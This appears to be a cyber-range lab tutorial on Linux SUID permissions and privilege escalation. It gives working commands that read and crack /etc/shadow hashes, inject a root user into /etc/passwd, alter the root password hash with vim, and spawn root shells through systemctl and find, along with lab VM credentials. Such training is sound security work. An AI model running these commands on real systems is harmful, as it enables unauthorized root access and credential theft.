## **INTRODUCTION**

### **WHAT IS SUID?**

SUID(Set User ID) is a special type of permission which allows a user to execute the files with owner / group permission. This therefore means that if the owner of the file is a high privileged user, and that file has user SUID enabled have suid permissions set to run with higher privileges.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the ssh service for web shell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|priv|password1|

For VPN access steps see the Rules section.

### **HOW TO SET SUID?**

We can change file permissions using `chmod` command by either using symbolic or numerical method which will replace `x`with `s` thus adding special execution permissions to specified files. See below image

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/dd6c57a0_MicrosoftTeams-image4.png)

**NB:** Letter `s` or `S` in the permission both represent for the SUID file

- R stands for Read — allows user to read the file content
    

- W stands for Write — allows user to write in the file
    
- X stands for Execute — allows user to execute the file
    
- s - indicates that the suid bit is on
    
- S - results after suid permissions are removed (`chmod u-x file_name`)
    

For numeric value `4777`

- 4 represent special permissions (SUID)
    
- 7 - owners permissions
    
- 7 - group permissions
    
- 7 - permissions for all other users
    

Take note that each level of the above permissions is represented by specific bits which create the numeric values above

- suid - 4 bits
    
- Read (r) - 4 bits
    
- Write (w) - 2 bits
    
- Execute (x) - 1 bits
    

The total value of read, write and execute all add up to `7` as full permissions on each level (`4+2+1 =7`)

**Example:**

We will create file named `"test"` on our current working directory, `ls -la` to check permissions then `chmod 4777 test` to enable suid permissions

```
 ls -la | grep test
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/810031a1_2022-03-16_11-39.png)

_Letter_ `S` _appears to show that the file was set with SUID bit_

### **HOW TO FIND SUID FILES**

The following commands will list all of the files with user SUID bit in the system

```
find / -perm -4000 -print 2>/dev/null

find / -perm -u=s -type f 2>/dev/null

find / -perm -4000 -exec ls -ldb {} \;
```

- **find** : Linux command to search for files
    
- **/** : to specify to start searching from the root directory
    
- **-perm** : is used to define the permissions to search for
    
- **-u=s** : search for files with the SUID permission
    
- **-type f** : search for regular file
    
- **2>dev/null** : suppress any errors by redirecting stderr stream to /dev/null
    

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/e60c8be9_2022-03-02_12-06.png)

The above image shows SUID enabled files in our Kali machine, which includes our earlier created file "test". The highlighted binaries are those that can be abused for

privilege escalation, we will see this in the next section.

## **PRIVILEGE ESCALATION**

Now that SUID basics is out of the way, let us dive in to examples of Privilege Escalation. Below are some binaries that can be used for privilege escalation once the SUID bit it set.

Please note they don't have suid bit set by default.

- vim
    
- chown
    
- cat
    
- find
    
- mv
    
- grep
    
- diff
    
- nano
    
- nmap
    
- ssh-keygen
    

**_NB:Since we are using our local kali machine for examples, after every privilege escalation task we will use_** `exit` **_command to lower our privileges to non-root user(_**`kali`**_)_**

`https://gtfobins.github.io/` has more details on how to exploit various SUID binaries.

### **GREP COMMAND**

Linux command-line tool that uses regular expression to search plain-text files, if SUID is enabled it can be abused to read restricted files.

We are going to use `grep` command to read `/etc/shadow` file, then use `john` to crack user password. For normal user grep has no privileges to read files, however in our case SUID is enabled.

```
grep ' ' /etc/shadow
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/8c0a2823_2022-03-16_09-24.png)

Copy kali hash and use john to crack

```
john hash --wordlist=pass.txt
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/839d77ca_2022-03-16_09-30.png)

With can switch to `kali` user to gain root access since the user has sudo permissions

```
su kali
sudo -i       #For both instances use kali password above
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/5f82e61c_2022-03-24_09-54.png)

### **MV COMMAND**

MV is a linux command-line tool used to move files or directories. If suid is enabled, it can be abused to add a new line to /etc/passwd. By default, the /etc/passwd is not writable by low privileged users.

For this example we are going to use `openssl` to generate a password hash, create a copy of `/etc/passwd` in `/tmp` folder then `echo` command to create a new user to a new file `passwd`. Alternatively, you can use your favorite text editor to add a new user to `passwd`

```
cd /tmp
openssl passwd -1 -salt book pass123
cp /etc/passwd passwd

nano passwd
#paste the below line that adds the book user with hash generated in the openssl command

book:$1$book$.rt7MBODJkZk6POioY4tx1:0:0:root:/root:/bin/bash

#save and exit

tail -5 passwd

mv passwd /etc/passwd
su book
```

After creating user `book`, we run `mv` to replace the new passwd file over the /etc/passwd then `su book` and enter password to elevate privileges.

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/84f860d4_2022-03-16_09-08.png)

### **VIM COMMAND**

Vim is a text editor which can be abused if SUID is enabled, an attacker can take advantage to get root access.

We are going to manipulate `/etc/shadow` the file by replacing the `root` account hash with `priv's` hash and login as `root` with `priv's` password.

The `/etc/shadow` file by default is not accessible by low privileged accounts.

```
vim /etc/shadow
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/d6878600_2022-03-16_11-08.png)

After modifying the root user's hash, we can save the file and exit out of vim.

```
:wq!
```

Then we can run `su root` and use `priv's password` that is **password1.**

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/cd7c4823_2022-03-16_11-14.png)

### **SYSTEMCTL COMMAND**

Linux software suite used to manage services and can be abused by creating a service that when started will execute an arbitrary command as root

In our example we are going to create SUID copy of `/bin/bash` binary which will be executed as root. We will modify `GTFObins` code for `systemctl` SUID

```
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "cp /bin/bash /tmp/bash && chmod +s /tmp/bash" 
[Install]
WantedBy=multi-user.target' > $TF
systemctl link $TF
systemctl enable --now $TF
/tmp/bash -p
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/42c6c464_2022-03-02_12-08.png)

### **FIND COMMAND**

Find is a unix command line utility used for searching files and directories. When find SUID binary is enabled, attackers can execute any command as root.

For our example, we are going to modify GTFObins code below to suit our environment by replacing `sh` with `bash`

```
find . -exec /bin/bash -p \; -quit
```

![](https://cdn.cyberranges.com/public/user/61e5074f16e4af00076b3120/1a22b090_2022-01-19_11-18.png)

## **CONCLUSION**

SUID is a double-sided sword which can help user perform many tasks easily and efficient, however attackers can take advantage and perform malicious activities

## **REFERENCES**

- https://gtfobins.github.io/